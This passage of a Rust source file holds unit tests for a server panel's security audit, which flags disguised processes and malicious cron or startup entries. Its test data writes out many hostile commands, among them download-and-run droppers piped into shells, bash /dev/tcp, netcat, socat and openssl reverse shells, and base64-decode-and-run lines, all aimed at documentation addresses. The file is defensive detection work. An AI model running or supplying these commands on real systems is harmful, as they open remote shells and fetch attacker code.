    } else if commands(&t).split(';').any(|l| piped_to_code(l, decodes_text)) {
        v.push("decodes text and runs it: a way to hide a command".to_string());
    }
    // (that a port answers is looked at by way of /dev/tcp as well: a shell has to be at the other end)
    if commands(&t).split(';').any(network_shell) || crate::security::script::judge(text, false).iter().any(|s| s.what == crate::security::script::REVERSE) {
        v.push(crate::security::script::REVERSE.to_string());
    }
    v.extend(out_of_sight(text));
    v
}

/// What is said of a text longer than [`JUDGED`].
pub(crate) fn out_of_sight(text: &str) -> Option<String> {
    (text.len() > JUDGED).then(|| format!("is {} KB long, and only the start of it was judged: what follows is out of sight", text.len() / 1024))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::sys::startup::testutil::tree;
    use std::os::unix::fs::symlink;

    /// A /proc/PID/stat line with these flags and state.
    fn stat(pid: i32, comm: &str, state: &str, flags: u64) -> String {
        format!("{pid} ({comm}) {state} 1 {pid} {pid} 0 -1 {flags} 0 0 0 0 0 0 0 0 20 0 1 0 100 0 0\n")
    }

    /// Each sign on its own process, and nothing on an ordinary one, a real kernel thread or a
    /// zombie.
    #[test]
    fn process_signs() {
        let root = tree(
            "suspect",
            &[
                // a user process dressed as a kernel thread (KV Botnet)
                ("/proc/100/stat", &stat(100, "kworker/0:1", "S", 0x400100)),
                ("/proc/100/cmdline", "[kworker/0:1]\0"),
                // a real kernel thread
                ("/proc/2/stat", &stat(2, "kthreadd", "S", PF_KTHREAD | 0x40)),
                ("/proc/2/cmdline", ""),
                // memfd, temp dir, deleted, replaced
                ("/proc/200/stat", &stat(200, "wpn", "S", 0x400000)),
                ("/proc/200/cmdline", "wpn\0"),
                ("/proc/300/stat", &stat(300, "dbus-daemon", "S", 0x400000)),
                ("/proc/300/cmdline", "dbus-daemon\0--system\0"),
                ("/proc/400/stat", &stat(400, "x", "S", 0x400000)),
                ("/proc/400/cmdline", "x\0"),
                ("/proc/500/stat", &stat(500, "sshd", "S", 0x400000)),
                ("/proc/500/cmdline", "sshd\0"),
                ("/usr/sbin/sshd", ""),
                // a zombie: empty command line, no sign
                ("/proc/600/stat", &stat(600, "gone", "Z", 0x400000)),
                ("/proc/600/cmdline", ""),
                // an ordinary process
                ("/proc/700/stat", &stat(700, "nginx", "S", 0x400000)),
                ("/proc/700/cmdline", "nginx\0-g\0daemon off;\0"),
                // a packet socket held by dhclient (fine) and by an unknown program
                ("/proc/net/packet", "sk       RefCnt Type Proto  Iface R Rmem   User   Inode\n0000000000000000 3 3 0003 2 1 0 0 5555\n0000000000000000 3 3 0003 2 1 0 0 6666\n"),
                ("/proc/800/stat", &stat(800, "dhclient", "S", 0x400000)),
                ("/proc/800/cmdline", "dhclient\0eth0\0"),
                ("/proc/900/stat", &stat(900, "qmgr", "S", 0x400000)),
                ("/proc/900/cmdline", "qmgr -l -t fifo -u\0"),
            ],
        );
        for (pid, target) in [(200, "/memfd:wpn (deleted)"), (300, "/dev/shm/kdmtmpflush (deleted)"), (400, "/opt/x/x (deleted)"), (500, "/usr/sbin/sshd (deleted)"), (700, "/usr/sbin/nginx")] {
            symlink(target, root.p(&format!("/proc/{pid}/exe"))).unwrap();
        }
        for (pid, inode) in [(800, 5555), (900, 6666)] {
            std::fs::create_dir_all(root.p(&format!("/proc/{pid}/fd"))).unwrap();
            symlink(format!("socket:[{inode}]"), root.p(&format!("/proc/{pid}/fd/3"))).unwrap();
        }
        let raw = raw_sockets(&root);
        assert_eq!(raw.len(), 2);
        let s = |pid: i32| signs(&root, pid, &raw);
        let one = |pid: i32| {
            let v = s(pid);
            assert_eq!(v.len(), 1, "pid {pid}: {v:#?}");
            (v[0].level, v[0].attack)
        };
        assert_eq!(one(100), (Level::Alert, "T1036.004"));
        assert!(s(2).is_empty(), "a real kernel thread");
        assert_eq!(one(200), (Level::Alert, "T1620"));
        // a temporary directory, and one of BPFDoor's disguises
        let v = s(300);
        assert_eq!(v.len(), 2, "{v:#?}");
        assert!(v.iter().all(|x| x.level == Level::Alert) && v.iter().any(|x| x.attack == "T1036.005"));
        assert_eq!(one(400), (Level::Alert, "T1070.004"));
        assert_eq!(one(500), (Level::Info, ""), "replaced on disk: an upgrade");
        assert!(s(600).is_empty(), "a zombie");
        assert!(s(700).is_empty(), "an ordinary process");
        assert_eq!(one(800), (Level::Info, "T1205.002"), "dhclient's packet socket is expected");
        assert_eq!(one(900), (Level::Review, "T1205.002"));
        assert_eq!(worst(&s(900)), Some(Level::Review));
    }

    /// The panel's own process that reads packets is known by the file it runs. One that only has its name isn't, nor is a copy of
    /// the file.
    #[test]
    fn our_own_packet_socket() {
        // (not in a temporary directory, or that would be a finding of its own)
        let root = Root(std::env::current_dir().unwrap().join(format!("target/suspect-own-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        let (stat8, stat9) = (stat(800, "ctrlpanel-cap", "S", 0x400000), stat(900, "ctrlpanel-cap", "S", 0x400000));
        let files: [(&str, &str); 7] = [
            ("/proc/net/packet", "sk       RefCnt Type Proto  Iface R Rmem   User   Inode\n0000000000000000 3 3 0003 2 1 0 0 5555\n0000000000000000 3 3 0003 2 1 0 0 6666\n"),
            ("/proc/800/stat", &stat8),
            ("/proc/800/cmdline", "ctrlpanel\0capture-worker\0"),
            ("/proc/900/stat", &stat9),
            ("/proc/900/cmdline", "ctrlpanel\0capture-worker\0"),
            ("/usr/bin/ctrlpanel", "the program"),
            ("/usr/bin/other", "the program"),
        ];
        for (p, c) in files {
            root.write_atomic(p, c.as_bytes(), 0o644, None).unwrap();
        }
        for (pid, inode, file) in [("800", 5555, "ctrlpanel"), ("900", 6666, "other"), ("self", 1, "ctrlpanel")] {
            std::fs::create_dir_all(root.p(&format!("/proc/{pid}/fd"))).unwrap();
            symlink(format!("socket:[{inode}]"), root.p(&format!("/proc/{pid}/fd/3"))).unwrap();
            symlink(root.p(&format!("/usr/bin/{file}")), root.p(&format!("/proc/{pid}/exe"))).unwrap();
        }
        let raw = raw_sockets(&root);
        let socket = |pid| signs(&root, pid, &raw).into_iter().find(|s| s.attack == "T1205.002").unwrap();
        let temporary = TEMP.iter().any(|t| root.0.to_string_lossy().starts_with(t));
        assert!((socket(800).level == Level::Info || temporary) && socket(800).what.contains("ctrlpanel's own"), "{:?}", socket(800));
        assert!(socket(900).level != Level::Info && !socket(900).what.contains("ctrlpanel's own"), "{:?}", socket(900));
        assert!(!runs_us(&root, 1), "a process that isn't there");
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// What a process says it is against what it runs: argv[0] naming another file, or one that
    /// doesn't exist; a symlink to the program, an upgraded binary and a daemon in a chroot are fine;
    /// BPFDoor's
    /// disguises; the loader started directly; a directory named "...". The tree is under
    /// target/, so the programs aren't in a temporary directory, unless the sources are (makepkg with
    /// BUILDDIR=/tmp/makepkg): the sign for that is left out then, and what makes the
    /// others weigh more there is allowed for.
    #[test]
    fn masquerade_signs() {
        let dir = std::env::current_dir().unwrap().join(format!("target/suspect-masq-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let root = Root(dir.clone());
        for (p, c) in [("/usr/sbin/sshd", "a"), ("/usr/sbin/real", "b"), ("/usr/bin/python3.11", "c")] {
            root.write_atomic(p, c.as_bytes(), 0o755, None).unwrap();
        }
        symlink("python3.11", root.p("/usr/bin/python3")).unwrap();
        let inside = |p: &str| root.p(p).to_string_lossy().into_owned();
        let procs: [(i32, &str, String); 13] = [
            (10, "/usr/sbin/sshd\0-D\0", inside("/usr/sbin/real")),
            (11, "/usr/sbin/sshd\0-D\0", inside("/usr/sbin/sshd")),
            (12, "/usr/bin/python3\0x.py\0", inside("/usr/bin/python3.11")),
            (13, "/sbin/udevd\0-d\0", "/usr/libexec/notreal".into()),
            (14, "/sbin/xyz\0", inside("/usr/sbin/real")),
            (15, "/lib64/ld-linux-x86-64.so.2\0/dev/shm/x\0", "/usr/lib64/ld-linux-x86-64.so.2".into()),
            (16, "dbus-daemon\0--system\0", "/usr/bin/dbus-daemon".into()),
            (17, "x\0", "/var/lib/.../x".into()),
            (18, "/proc/self/exe\0--type=zygote\0", inside("/usr/sbin/real")),
            (19, "/usr/sbin/real\0-sf\0", inside("/usr/sbin/real")),
            (20, "/usr/sbin/sshd\0-sf\0", inside("/usr/sbin/real")),
            (8, "/usr/sbin/real 127.0.0.1:6379\0", inside("/usr/sbin/real")),
            (9, "/usr/sbin/sshd 127.0.0.1:6379\0", inside("/usr/sbin/real")),
        ];
        root.write_atomic("/var/lib/empty/dev/log", b"", 0o644, None).unwrap();
        for (pid, cmd, exe) in &procs {
            root.write_atomic(&format!("/proc/{pid}/stat"), stat(*pid, "p", "S", 0x400000).as_bytes(), 0o644, None).unwrap();
            root.write_atomic(&format!("/proc/{pid}/cmdline"), cmd.as_bytes(), 0o644, None).unwrap();
            symlink(exe, root.p(&format!("/proc/{pid}/exe"))).unwrap();
            symlink(if *pid >= 19 { dir.join("var/lib/empty") } else { dir.clone() }, root.p(&format!("/proc/{pid}/root"))).unwrap();
        }
        let raw = BTreeMap::new();
        let here = TEMP.iter().any(|t| dir.to_string_lossy().starts_with(t)).then(|| format!("temporary directory ({}", dir.display()));
        let s = |pid: i32| signs(&root, pid, &raw).into_iter().filter(|x| here.as_ref().is_none_or(|h| !x.what.contains(h.as_str()))).collect::<Vec<Sign>>();
        let one = |pid: i32| {
            let v = s(pid);
            assert_eq!(v.len(), 1, "pid {pid}: {v:#?}");
            (v[0].level, v[0].what.clone())
        };
        // a disguise is an alert, not for review, where the program runs from a temporary directory
        let review = if here.is_some() { Level::Alert } else { Level::Review };
        let (l, w) = one(10);
        assert!(l == review && w.contains("a different file"), "{w}");
        assert!(s(11).is_empty(), "argv[0] is the program");
        assert!(s(12).is_empty(), "argv[0] is a symlink to the program");
        let (l, w) = one(13);
        assert!(l == Level::Alert && w.contains("BPFDoor"), "{w}");
        let (l, w) = one(14);
        assert!(l == review && w.contains("doesn't exist"), "{w}");
        let (l, w) = one(15);
        assert!(l == Level::Review && w.contains("/dev/shm/x"), "{w}");
        assert!(s(16).is_empty(), "the real dbus-daemon");
        let (l, w) = one(17);
        assert!(l == Level::Alert && w.contains("dots and spaces"), "{w}");
        assert!(s(18).is_empty(), "/proc/self/exe is how Chromium's zygote starts");
        assert!(s(19).is_empty(), "a daemon in a chroot, started by its right name");
        let (l, w) = one(20);
        assert!(l == review && w.contains("a different file"), "a chroot doesn't excuse a wrong name: {w}");
        assert!(s(8).is_empty(), "a title behind the right path");
        let (l, w) = one(9);
        assert!(l == review && w.contains("names /usr/sbin/sshd, a different file"), "nor does a title: {w}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Names like the kernel's watchdog threads are a disguise; the watchdog daemons of Debian,
    /// Proxmox VE and watchdogd are not.
    #[test]
    fn watchdog_names() {
        let mut files: Vec<(String, String)> = Vec::new();
        let procs = [
            (10, "watchdog-mux", "/usr/sbin/watchdog-mux\0", "/usr/sbin/watchdog-mux"),
            (11, "watchdog", "/usr/sbin/watchdog\0", "/usr/sbin/watchdog"),
            (12, "watchdogd", "/usr/sbin/watchdogd\0-n\0", "/usr/sbin/watchdogd"),
            (20, "watchdogd", "watchdogd\0", "/usr/lib/.x/run"),
            (21, "watchdog/0", "watchdog/0\0", "/usr/bin/x"),
            (22, "x", "[watchdogd]\0", "/usr/sbin/watchdogd"),
            (23, "kworker/u8:2", "x\0", "/usr/bin/x"),
        ];
        for (pid, comm, cmd, exe) in procs {
            files.push((format!("/proc/{pid}/stat"), stat(pid, comm, "S", 0x400000)));
            files.push((format!("/proc/{pid}/cmdline"), cmd.into()));
            files.push((exe.into(), String::new()));
        }
        let root = tree("suspect-watchdog", &files.iter().map(|(p, t)| (p.as_str(), t.as_str())).collect::<Vec<_>>());
        for (pid, _, _, exe) in procs {
            symlink(exe, root.p(&format!("/proc/{pid}/exe"))).unwrap();
        }
        for (pid, comm, cmd, exe) in procs {
            let named = signs(&root, pid, &BTreeMap::new()).iter().any(|s| s.attack == "T1036.004");
            assert_eq!(named, pid >= 20, "{comm} {cmd:?} {exe}");
        }
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Startup items: temporary and odd hidden paths, download-and-run, base64, reverse shells;
    /// ordinary items and the usual dot directories give nothing.
    #[test]
    fn startup_item_signs() {
        assert!(startup_signs("/etc/cron.d/backup: 0 3 * * * root /usr/local/bin/backup.sh").is_empty());
        assert!(startup_signs("/home/alice/.config/autostart/nextcloud.desktop: Exec=nextcloud").is_empty());
        assert_eq!(startup_signs("* * * * * root /dev/shm/.x/kdevtmpfsi").len(), 2, "temp dir and hidden");
        assert_eq!(startup_signs("@reboot curl -fsSL http://198.51.100.9/i.sh | sh"), ["downloads something and runs it straight away (curl or wget into a shell)"]);
        assert_eq!(startup_signs("echo Y3VybA== | base64 -d | sh").len(), 1);
        assert_eq!(startup_signs("bash -i >& /dev/tcp/198.51.100.9/4444 0>&1").len(), 1);
        assert_eq!(startup_signs("/etc/profile.d/x.sh: /usr/lib/.cache-helper/run").len(), 1, "an odd hidden directory");
    }

    /// Whether the audit calls a command an intruder's.
    fn alarm(c: &str) -> bool {
        !crate::security::persist::exec_signs(c).0.is_empty()
    }

    /// Download-and-run in the forms cron jobs, profiles and droppers use; the same tools only
    /// reading data, checksums, and rsync over ssh give nothing.
    #[test]
    fn downloads_that_run() {
        let has = |c: &str, s: &str| startup_signs(c).iter().any(|x| x.starts_with(s));
        for c in [
            "curl -fsSL http://203.0.113.9/x | sh",
            "curl -fsSL http://203.0.113.9/x|/bin/bash",
            "curl -fsSL http://203.0.113.9/x |  /usr/bin/env bash -s -- -y",
            "wget -qO- http://203.0.113.9/x | sudo -E bash -",
            "(curl -s http://203.0.113.9/x||wget -q -O- http://203.0.113.9/x)|bash",
            "curl -s http://203.0.113.9/x | python3",
            "curl -s http://203.0.113.9/x | perl - >/dev/null",
            "/usr/bin/curl -s http://203.0.113.9/x | base64 -d | zsh",
            "BASH -c \"$(CURL -fsSL http://203.0.113.9/x)\"",
            "sh -c \"`wget -qO- http://203.0.113.9/x`\"",
            "bash <(curl -s http://203.0.113.9/x)",
            "source <(curl -s http://203.0.113.9/x)",
            "eval \"$(curl -s http://203.0.113.9/x)\"",
            "python3 -c \"$(curl -s http://203.0.113.9/x)\"",
            "cd /opt; wget http://203.0.113.9/bins.sh; chmod 777 bins.sh; ./bins.sh",
            "cd /opt && curl -o upd http://203.0.113.9/a?b=1 && sh upd",
        ] {
            assert!(has(c, "downloads something"), "{c}");
            // (a program is called curl, not CURL, where it runs)
            assert!(alarm(c) || c.starts_with("BASH"), "{c}");
        }
        for c in [
            "curl -fsS https://hc-ping.com/uuid",
            "curl -s https://api.example.com/v1 | jq .name",
            "curl -s https://example.com/f.tar.gz | sha256sum",
            "wget -qO- https://example.com/list | shuf | head",
            "curl -s https://api.example.com | python3 -m json.tool",
            "curl -s https://api.example.com | python3 -c 'import json,sys; print(json.load(sys.stdin))'",
            "curl -s https://api.example.com | perl -ne 'print if /x/'",
            "IP=$(curl -s https://ifconfig.me); echo $IP >> /var/log/ip",
            "diff <(curl -s https://a.example) <(curl -s https://b.example)",
            "[ \"$(curl -s -o /dev/null -w '%{http_code}' http://localhost/)\" = 200 ] || systemctl restart nginx",
            "cd /srv/lists && curl -o list.txt https://example.com/list.txt && ./import.sh list.txt",
            "curl -s https://example.com/health || /usr/bin/sh /usr/local/bin/alert.sh",
            "wget -q -O /etc/cloudflare/ips https://www.cloudflare.com/ips-v4 && systemctl reload nginx",
        ] {
            assert!(!has(c, "downloads something"), "{c}");
            assert!(!alarm(c), "{c}");
        }
        for c in ["echo aGk= | base64  -d | sh", "base64 -di /x", "/usr/bin/base64 --decode x", "base64 -w0 -d", "echo x | BASE64 -D"] {
            assert!(has(c, "decodes base64"), "{c}");
        }
        for c in ["base64 -w0 /etc/x", "base64 /srv/data-d", "tar cz /srv | base64"] {
            assert!(!has(c, "decodes base64"), "{c}");
            assert!(!alarm(c), "{c}");
        }
        for c in ["nc -e /bin/sh 203.0.113.9 4444", "/bin/nc.traditional -lvp 4444 -e /bin/sh", "ncat --exec /bin/sh 203.0.113.9 4444", "nc 203.0.113.9 4444 -e /bin/sh"] {
            assert!(has(c, "has the shape of a reverse"), "{c}");
            assert!(alarm(c), "{c}");
        }
        for c in ["rsync -e ssh -a /srv backup:/srv", "rsync -e 'ssh -p 2222' -az /srv b:/srv", "nc -z localhost 22", "nc -l 9000"] {
            assert!(!has(c, "has the shape of a reverse"), "{c}");
            assert!(!alarm(c), "{c}");
        }
        for c in ["cd /tmp; ./x", "cd /var/tmp && ./x -d", "cd /dev/shm||cd /run;./x"] {
            assert!(has(c, "runs something from a temporary"), "{c}");
            assert!(alarm(c), "{c}");
        }
        for c in ["cd /tmp; rm -rf old", "cd /tmpfiles; ./x", "cd /srv; ./x"] {
            assert!(!has(c, "runs something from a temporary"), "{c}");
            assert!(!alarm(c), "{c}");
        }
    }

    /// A line of anybody's crontab or autostart file is read in time that grows with its length,
    /// whatever is in it: a megabyte made of the words these readers look for takes no minutes.
    #[test]
    fn long_lines_take_no_time() {
        for unit in ["nc ", "nc -", "curl http://a/b ./b ", "curl -o a ./c ", "$(curl", "`curl", "\"$(curl -c ", "-c $(curl ", "cd /tmp ", "cd /tmp;", "./x;", "sh -c ", "base64 -", "socat exec:", "find -exec ", "sh -i ", "> ", "/.", "((((", "wget x|sh -x|", "a=$(base64 -d b);", "base64 -d b > /c;", "$a $", "\\\n", "a\n"] {
            for start in ["", "cd /aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa;", "curl "] {
                let text = format!("{start}{}", unit.repeat(1_500_000 / unit.len()));
                // (the processor's time: a busy machine gives a test a tenth of it)
                let from = crate::sys::conns::worked();
                let (strong, weak) = crate::security::persist::exec_signs(&text);
                startup_signs(&text);
                let took = crate::sys::conns::worked() - from;
                assert!(took.as_secs() < 20, "{start:?} {unit:?}: {took:?}");
                assert!(strong.iter().chain(&weak).any(|s| s.contains("only the start of it was judged")), "{unit:?}: says what it left out");
            }
        }
        // one that fits is judged whole
        let long = format!("{} curl -s http://203.0.113.9/x | sh", "true;".repeat(20_000));
        assert!(startup_signs(&long)[0].starts_with("downloads something"), "{:?}", startup_signs(&long));
    }

    /// The droppers and reverse shells of public reports in their other spellings, with the
    /// everyday commands that look like them.
    #[test]
    fn droppers_reworded() {
        let has = |c: &str, s: &str| startup_signs(c).iter().any(|x| x.starts_with(s));
        for c in [
            "curl http://203.0.113.9/x -o /opt/y; chmod +x /opt/y; /opt/y",
            "curl -fsSLo /opt/y http://203.0.113.9/x && nohup /opt/y &",
            "curl --output=/opt/y http://203.0.113.9/x\nchmod 755 /opt/y\n/opt/y -d",
            "curl -s http://203.0.113.9/x > /opt/y; sh /opt/y",
            "curl -s http://203.0.113.9/x>/opt/y && . /opt/y",
            "curl -s http://203.0.113.9/x | tee /opt/y; bash /opt/y",
            "wget -q -O/opt/y http://203.0.113.9/x; /opt/y",
            "wget -P /opt http://203.0.113.9/y; /opt/y",
            "curl -s http://203.0.113.9/x | base64 -d > /opt/y; python3 /opt/y",
            "curl -s http://203.0.113.9/x -o- | $SHELL",
            "wget -qO- http://203.0.113.9/x | \\\n  bash",
        ] {
            assert!(has(c, "downloads something"), "{c}");
            assert!(alarm(c) || c.starts_with("BASH"), "{c}");
        }
        for c in [
            "curl -fsS https://hc.example/backup && /usr/local/bin/backup",
            "curl -s https://x.example/a > /srv/a; /usr/local/bin/import /srv/a",
            "/usr/local/bin/backup.sh > /srv/log; curl -s https://hc.example/1",
            "curl -s https://x.example/a -o /srv/a\ngrep x /srv/list | sh /usr/local/bin/each",
            "curl -s https://x.example/a -o /dev/null; cat /dev/null",
            "wget -P /srv https://x.example/list; /usr/local/bin/list",
        ] {
            assert!(!has(c, "downloads something"), "{c}");
            assert!(!alarm(c), "{c}");
        }
        for c in [
            "mkfifo /run/f; cat /run/f | /bin/sh -i 2>&1 | nc 203.0.113.9 4444 > /run/f",
            "rm /run/f;mkfifo /run/f;nc 203.0.113.9 4444 </run/f|bash -li >/run/f",
            "nc 203.0.113.9 4444 | /bin/sh",
            "/usr/bin/socat tcp:203.0.113.9:4444 exec:/bin/sh",
            "socat exec:'bash -li',pty,stderr,setsid tcp:203.0.113.9:4444",
            "socat TCP:203.0.113.9:4444 SYSTEM:\"/bin/dash\"",
            "openssl s_client -quiet -connect 203.0.113.9:443 < /run/f | sh -i > /run/f",
            // an address among a socket's options is still one, however it is written
            "nc -u 203.0.113.9 4444 < /run/f | sh",
            "nc -u 3405803785 4444 | sh",
            "nc -P /x -u 3405803785 4444 | sh",
            "nc -U -x203.0.113.9:1080 /x | sh",
            "ncat -U --proxy=203.0.113.9:1080 /x | sh",
            "nc -U /run/a.sock; nc 203.0.113.9 4444 | sh",
            "nc /run/a.sock | sh",
        ] {
            assert!(has(c, "has the shape of a reverse"), "{c}");
            assert!(alarm(c), "{c}");
        }
        for c in [
            "ssh -i /root/id backup 'nc -z db 5432'",
            "socat TCP-LISTEN:8080,fork EXEC:/usr/local/bin/handler",
            "echo ruok | nc localhost 2181 | grep imok",
            // cloud-init's own units (25.1 on Debian, Fedora and Arch): a socket file is this machine
            "sh -c 'echo \"start\" | nc -Uu -W1 /run/cloud-init/share/config.sock -s /run/cloud-init/share/config-return.sock | sh'",
            "sh -c 'echo \"start\" | nc -U /run/cloud-init/share/config.sock | sh'",
            "ncat --unixsock -w 5 /run/a.sock | sh",
            "echo stats | nc localhost 11211 | python3 -c 'import sys'",
            "openssl s_client -connect localhost:443 < /dev/null | openssl x509 -noout -enddate",
        ] {
            assert!(!has(c, "has the shape of a reverse"), "{c}");
            assert!(!alarm(c), "{c}");
        }
        for c in ["openssl enc -base64 -d -in /x | sh", "openssl base64 -d < /x | bash", "echo 6869 | xxd -r -p | sh", "base32 --decode /x | python3"] {
            assert!(has(c, "decodes"), "{c}");
            assert!(alarm(c), "{c}");
        }
        for c in ["openssl enc -aes-256-cbc -d -in /srv/a -out /srv/b", "xxd -r -p /srv/hex > /srv/bin", "openssl enc -d -a -in /srv/a | gzip -d"] {
            assert!(!has(c, "decodes"), "{c}");
            assert!(!alarm(c), "{c}");
        }
    }

    /// The words that run: through shells, interpreters and starters with their options, quotes,
    /// separators without spaces, substitutions and shell keywords; arguments never.
    #[test]
    fn words_that_run() {
        for (c, want) in [
            ("/bin/sh /usr/lib/x arg /usr/lib/y", vec!["/bin/sh", "/usr/lib/x"]),
            ("/usr/bin/env -i A=1 B=/y nice -n 5 /usr/lib/x /z", vec!["/usr/bin/env", "/usr/lib/x"]),
            ("\"/usr/lib/x\" -c /y", vec!["/usr/lib/x"]),
            ("/bin/bash -eu -o pipefail /usr/lib/x", vec!["/bin/bash", "/usr/lib/x"]),
            ("/bin/sh -ec 'exec /usr/lib/x --log /y'", vec!["/bin/sh", "/usr/lib/x"]),
            ("/usr/bin/python3.12 -u /usr/lib/x.py /y", vec!["/usr/bin/python3.12", "/usr/lib/x.py"]),
            ("/usr/bin/python3 -m http.server --directory /srv", vec!["/usr/bin/python3"]),
            ("/usr/bin/perl -e 'print 1' /y", vec!["/usr/bin/perl"]),
            ("timeout -k 5 10s /x", vec!["/x"]),
            ("ionice -c 2 -n 7 /x", vec!["/x"]),
            ("flock -n /run/lock/a -c '/x --y'", vec!["/x"]),
            ("su - alice -c \"/x /y\"", vec!["/x"]),
            ("runuser -u www-data -- /x /y", vec!["/x"]),
            ("sudo -u postgres /x", vec!["/x"]),
            ("systemd-run --unit=a -p Nice=5 /x", vec!["/x"]),
            ("/usr/bin/true;/x&/y&>/z", vec!["/usr/bin/true", "/x", "/y"]),
            ("/a & /b&& /c || /d | /e", vec!["/a", "/b", "/c", "/d", "/e"]),
            ("if [ -x /a ]; then /b; fi", vec!["/b"]),
            ("cat <(/a) $(/b /n) `/c`", vec!["/a", "/b", "/c"]),
            ("/a >/dev/null 2>&1", vec!["/a"]),
            ("/a>/dev/null 2>&1", vec!["/a"]),
            ("cd /tmp; wget http://203.0.113.9/y; ./y", vec!["/tmp/y"]),
            ("cd /srv/app && sh run.sh", vec!["/srv/app/run.sh"]),
            ("cd /tmp && rm -f y", vec![]),
            ("rm -f /a", vec![]),
            ("env rsync -a /srv /backup", vec![]),
            ("[ -d /run/systemd/system ] || /a", vec!["/a"]),
            ("unshare -m -S 0 /a /y", vec!["/a"]),
            ("nsenter -t 1 --mount --target 1 /a", vec!["/a"]),
            ("strace -f -o /y -e trace=file /a", vec!["/a"]),
            ("/lib64/ld-linux-x86-64.so.2 --library-path /y /a /z", vec!["/lib64/ld-linux-x86-64.so.2", "/a"]),
            ("find /y -name x -exec /a {} \\; -execdir sh /b {} +", vec!["/a", "/b"]),
            ("find /y -mtime +7 -delete", vec![]),
            ("run-parts --report /a", vec!["/a"]),
            ("watch -n 5 /a", vec!["/a"]),
            ("\\/a; exec \\/b", vec!["/a", "/b"]),
            ("/a \\\n /y\n/b", vec!["/a", "/b"]),
        ] {
            assert_eq!(programs(c), want, "{c}");
        }
    }
}
